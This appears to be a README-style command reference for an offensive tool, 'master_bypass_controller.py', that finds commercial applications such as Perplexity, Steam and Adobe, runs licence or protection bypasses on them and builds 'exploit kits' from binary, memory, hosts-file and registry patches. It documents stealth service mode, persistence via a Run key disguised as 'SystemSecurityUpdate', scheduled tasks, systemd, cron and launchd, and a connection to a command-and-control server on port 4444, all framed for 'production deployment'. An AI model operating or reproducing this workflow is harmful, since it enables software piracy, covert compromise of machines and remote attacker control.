# ULTIMATE UNIFIED MASTER CONTROLLER - FULL CLI COMMAND REFERENCE

## 🎯 COMPLETE CLI COMMAND REFERENCE

### Basic Commands

#### 1. Full Autonomous Operation
```bash
python master_bypass_controller.py --full
```
**Executes:** Complete autonomous workflow
- Phase 1: Target Discovery
- Phase 2: Network Interception Setup
- Phase 3: Bypass Execution (with Threat Intelligence E-Score boosting)
- Phase 4: Persistence Establishment (cross-platform)
- Phase 5: C&C Connection
- Phase 6: Report Generation
- Phase 7: Exploit Kit Generation (for high-scoring targets)

**Output:**
- Operation report: `bypass_operation_report_YYYYMMDD_HHMMSS.json`
- Exploit kits: `pull_reports/exploit_kits/{target}_exploit_kit_*/`

---

#### 2. Discover Targets Only
```bash
python master_bypass_controller.py --discover
```
**Output:**
```
[*] Discovering targets...
[+] Found target: Perplexity
[+] Found target: Steam
[+] Discovered 12 potential targets

[+] Discovered 12 targets:
  • Perplexity
  • Discord
  • Spotify
  • Adobe
  • Steam
  ...
```

---

#### 3. Execute Bypasses Only
```bash
# On all discovered targets
python master_bypass_controller.py --exploit

# On specific targets
python master_bypass_controller.py --exploit --targets Perplexity Steam Adobe
```
**What it does:**
- Discovers targets (if not specified)
- Applies threat intelligence E-Score boosting
- Executes bypasses using Universal Bypass Library
- Generates results report
- **Does NOT:** Install persistence or connect to C2

---

#### 4. Service Mode (Background Operation)
```bash
python master_bypass_controller.py --service
```
**Features:**
- Stealth mode enabled (minimal output)
- Background operation
- Automatic persistence installation
- C2 connection maintained
- Threat intelligence feed running (hourly updates)
- Perfect for autonomous deployment

**Keeps running until Ctrl+C**

---

#### 5. Cleanup (Rollback All Modifications)
```bash
python master_bypass_controller.py --cleanup
```
**What it does:**
- Executes all registered rollback commands from Autonomous Cleanup Engine
- Removes persistence mechanisms
- Restores hosts file
- Cleans registry entries
- Removes scheduled tasks/services
- Restores all modified files from backups

**Output:**
```
[*] Cleaning up operation...
[*] Registry modification: Software\Microsoft\Windows\CurrentVersion\Run\SystemSecurityUpdate
    Command: reg delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v SystemSecurityUpdate /f
[+] Cleanup successful

[+] Cleanup complete
[+] Total Actions: 5
[+] Successful: 5
[!] Failed: 0
```

---

#### 6. Generate Exploit Kit
```bash
python master_bypass_controller.py --exploit-kit Perplexity
```
**What it does:**
- Discovers target
- Executes bypass
- Generates complete exploit kit with:
  - Binary patches (binary_patches.json)
  - Hosts redirects (hosts_redirects.txt)
  - Registry modifications (registry_modifications.reg)
  - Database patches (database_patches.sql)
  - Memory patches (memory_patches.json)
  - Automation script (apply_exploit.py)
  - Metadata & rollback (metadata.json)

**Output Location:**
```
pull_reports/exploit_kits/Perplexity_exploit_kit_20250107_120000/
```

---

## ⚙️ ADVANCED OPTIONS

### C2 Configuration
```bash
# Custom C2 server
python master_bypass_controller.py --full --c2-host 192.168.1.100 --c2-port 4444

# Skip C2 connection
python master_bypass_controller.py --full --no-c2
```

### Persistence Control
```bash
# Skip persistence installation
python master_bypass_controller.py --full --no-persistence
```

### Network Interception
```bash
# Skip network interception
python master_bypass_controller.py --full --no-network
```

### Verbose Output
```bash
# Verbose mode (disable stealth, show all output)
python master_bypass_controller.py --full --verbose
```

### Dry Run Mode
```bash
# Dry run (no actual modifications, testing only)
python master_bypass_controller.py --full --dry-run
```

### Custom Output Directory
```bash
python master_bypass_controller.py --full --output /path/to/output
```

---

## 🔄 COMPLETE WORKFLOW EXAMPLES

### Example 1: Quick Test Workflow
```bash
# Step 1: Discover targets
python master_bypass_controller.py --discover

# Step 2: Test bypass on one target (verbose for debugging)
python master_bypass_controller.py --exploit --targets Perplexity --verbose

# Step 3: Generate exploit kit
python master_bypass_controller.py --exploit-kit Perplexity

# Step 4: Review exploit kit
cd pull_reports/exploit_kits/Perplexity_exploit_kit_*/
cat README.md

# Step 5: Cleanup
python master_bypass_controller.py --cleanup
```

---

### Example 2: Production Deployment
```bash
# Deploy as service with custom C2
python master_bypass_controller.py --service --c2-host YOUR_C2_IP --c2-port 4444

# Controller runs in background:
# - Automatic target discovery
# - Continuous threat intelligence updates (every hour)
# - Autonomous bypass execution
# - C2 connection maintained with health checks
# - Exploit kits generated automatically for high-scoring targets
# - All modifications tracked for rollback

# Monitor via C2 connection or check logs
# Cleanup when needed:
python master_bypass_controller.py --cleanup
```

---

### Example 3: Research & Analysis
```bash
# Step 1: Discover all targets
python master_bypass_controller.py --discover

# Step 2: Execute bypasses on multiple targets
python master_bypass_controller.py --exploit --targets Perplexity Steam Adobe --verbose

# Step 3: Generate exploit kits for successful targets
python master_bypass_controller.py --exploit-kit Perplexity
python master_bypass_controller.py --exploit-kit Steam

# Step 4: Review exploit kits
ls pull_reports/exploit_kits/
cat pull_reports/exploit_kits/*/README.md

# Step 5: Cleanup
python master_bypass_controller.py --cleanup
```

---

### Example 4: Cross-Platform Deployment

#### Windows
```bash
python master_bypass_controller.py --service
# Uses: Registry, Startup Folder, Scheduled Tasks, Services
```

#### Linux
```bash
python3 master_bypass_controller.py --service
# Uses: Systemd Services, Cron Jobs
# Requires: sudo for systemd
```

#### macOS
```bash
python3 master_bypass_controller.py --service
# Uses: Launchd Plists
# Requires: User permissions
```

---

## 📊 OUTPUT FILES

### Operation Reports
```
bypass_operation_report_YYYYMMDD_HHMMSS.json
```
**Contains:**
- Session ID
- System information
- Targets discovered
- Bypass results with E-Scores
- Methods used
- Threat intelligence statistics
- Execution time

### Exploit Kits
```
pull_reports/exploit_kits/{target}_exploit_kit_YYYYMMDD_HHMMSS/
├── README.md                    # Complete documentation
├── binary_patches.json          # Binary memory patches
├── hosts_redirects.txt          # DNS redirections
├── registry_modifications.reg   # Registry changes
├── database_patches.sql        # SQL patches
├── memory_patches.json          # Runtime memory patches
├── apply_exploit.py            # Automation script
└── metadata.json               # Metadata & rollback commands
```

### Database Storage
```
pull_reports/umc_unified.db     # Unified database (SQLite/PostgreSQL)
pull_reports/umc_scores.db       # E-Score database
```

---

## 🎯 COMMON USE CASES

### Use Case 1: Quick Bypass Test
```bash
python master_bypass_controller.py --exploit --targets Perplexity --verbose
```

### Use Case 2: Production Deployment
```bash
python master_bypass_controller.py --service --c2-host YOUR_SERVER --c2-port 4444
```

### Use Case 3: Research & Analysis
```bash
python master_bypass_controller.py --discover
python master_bypass_controller.py --exploit-kit Perplexity
cd pull_reports/exploit_kits/Perplexity_exploit_kit_*/
cat README.md
```

### Use Case 4: Cleanup After Testing
```bash
python master_bypass_controller.py --cleanup
```

### Use Case 5: Dry Run Testing
```bash
python master_bypass_controller.py --full --dry-run --verbose
```

---

## 🔧 TROUBLESHOOTING

### Module Import Errors
```bash
# Install dependencies
pip install colorama psutil cryptography

# Or install all at once
pip install -r requirements.txt
```

### Permission Errors
```bash
# Windows: Run as Administrator
# Right-click PowerShell → Run as Administrator

# Linux: Use sudo
sudo python3 master_bypass_controller.py --full

# macOS: Grant permissions in System Preferences → Security & Privacy
```

### C2 Connection Failed
```bash
# Check C2 server is running
# Use custom host/port
python master_bypass_controller.py --full --c2-host 192.168.1.100 --c2-port 4444

# Or skip C2
python master_bypass_controller.py --full --no-c2
```

### Cleanup Failed
```bash
# Check cleanup actions
python -c "
from autonomous_cleanup_engine import AutonomousCleanupEngine
engine = AutonomousCleanupEngine()
stats = engine.get_statistics()
print(stats)
"

# Execute cleanup manually
python master_bypass_controller.py --cleanup
```

---

## 📝 HELP COMMAND

```bash
python master_bypass_controller.py --help
```

**Shows:**
- All available options
- Usage examples
- Command descriptions

---

## 🎓 BEST PRACTICES

1. **Always test in dry-run first:**
   ```bash
   python master_bypass_controller.py --full --dry-run
   ```

2. **Use verbose mode for debugging:**
   ```bash
   python master_bypass_controller.py --full --verbose
   ```

3. **Cleanup after testing:**
   ```bash
   python master_bypass_controller.py --cleanup
   ```

4. **Review exploit kits before deployment:**
   ```bash
   cat pull_reports/exploit_kits/*/README.md
   ```

5. **Monitor threat intelligence:**
   - Threat intelligence updates automatically every hour
   - Check stats via database or Python API

---

## 🚨 IMPORTANT NOTES

- **Service Mode:** Runs in background, minimal output, perfect for autonomous deployment
- **Cleanup:** Always run cleanup after testing to restore system state
- **Exploit Kits:** Generated automatically for targets with E-Score > 60
- **Cross-Platform:** Works on Windows, Linux, and macOS automatically
- **Threat Intelligence:** Updates in background every hour, boosts E-Scores automatically
- **Autonomous Cleanup:** All modifications tracked automatically, rollback available on demand

---

## 📚 RELATED DOCUMENTATION

- `UMC_CLI_GUIDE.md` - Detailed CLI guide
- `UMC_CLI_QUICK_REFERENCE.md` - Quick reference card
- `UMC_AUTONOMOUS_ARCHITECTURE.md` - Architecture overview
- `UNIFIED_BYPASS_README.md` - Bypass library documentation

